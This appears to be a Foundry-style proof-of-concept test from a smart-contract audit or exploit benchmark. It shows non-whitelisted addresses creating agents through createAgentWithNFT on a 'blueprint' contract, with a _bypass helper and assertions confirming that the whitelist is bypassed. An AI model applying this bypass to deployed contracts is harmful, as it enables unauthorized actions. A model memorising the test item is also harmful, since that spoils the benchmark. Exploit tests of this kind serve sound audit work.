// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L02_r1 is ExhibitHarness {
    MockERC721 internal nft;

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(address(0xB0B1), 1);
        nft.mint(address(0xB0B2), 2);
        nft.mint(address(this), 3);
    }

    function _createAs(address who, bytes32 pid, uint256 tokenId) private {
        vm.prank(who);
        blueprint.createAgentWithNFT(
            pid,
            "proposal",
            address(0),
            "https://app.crestal.network",
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupNFT();

        address a1 = address(0xB0B1);
        address a2 = address(0xB0B2);

        assertFalse(blueprint.isWhitelistUser(a1), "a1 unexpectedly whitelisted");
        assertFalse(blueprint.isWhitelistUser(a2), "a2 unexpectedly whitelisted");

        _createAs(a1, keccak256("project-1"), 1);
        _createAs(a2, keccak256("project-2"), 2);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            keccak256("project-3"),
            "proposal",
            address(0),
            "https://app.crestal.network",
            3
        );
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint8(blueprint.nftTokenIdMap(1)), 2, "token 1 not consumed");
        assertEq(uint8(blueprint.nftTokenIdMap(2)), 2, "token 2 not consumed");
        assertEq(uint8(blueprint.nftTokenIdMap(3)), 2, "token 3 not consumed");

        assertTrue(blueprint.getLatestDeploymentRequestID(a1) != bytes32(0), "a1 agent not recorded");
        assertTrue(blueprint.getLatestDeploymentRequestID(a2) != bytes32(0), "a2 agent not recorded");
        assertTrue(blueprint.getLatestDeploymentRequestID(address(this)) != bytes32(0), "bypass agent not recorded");
    }
}
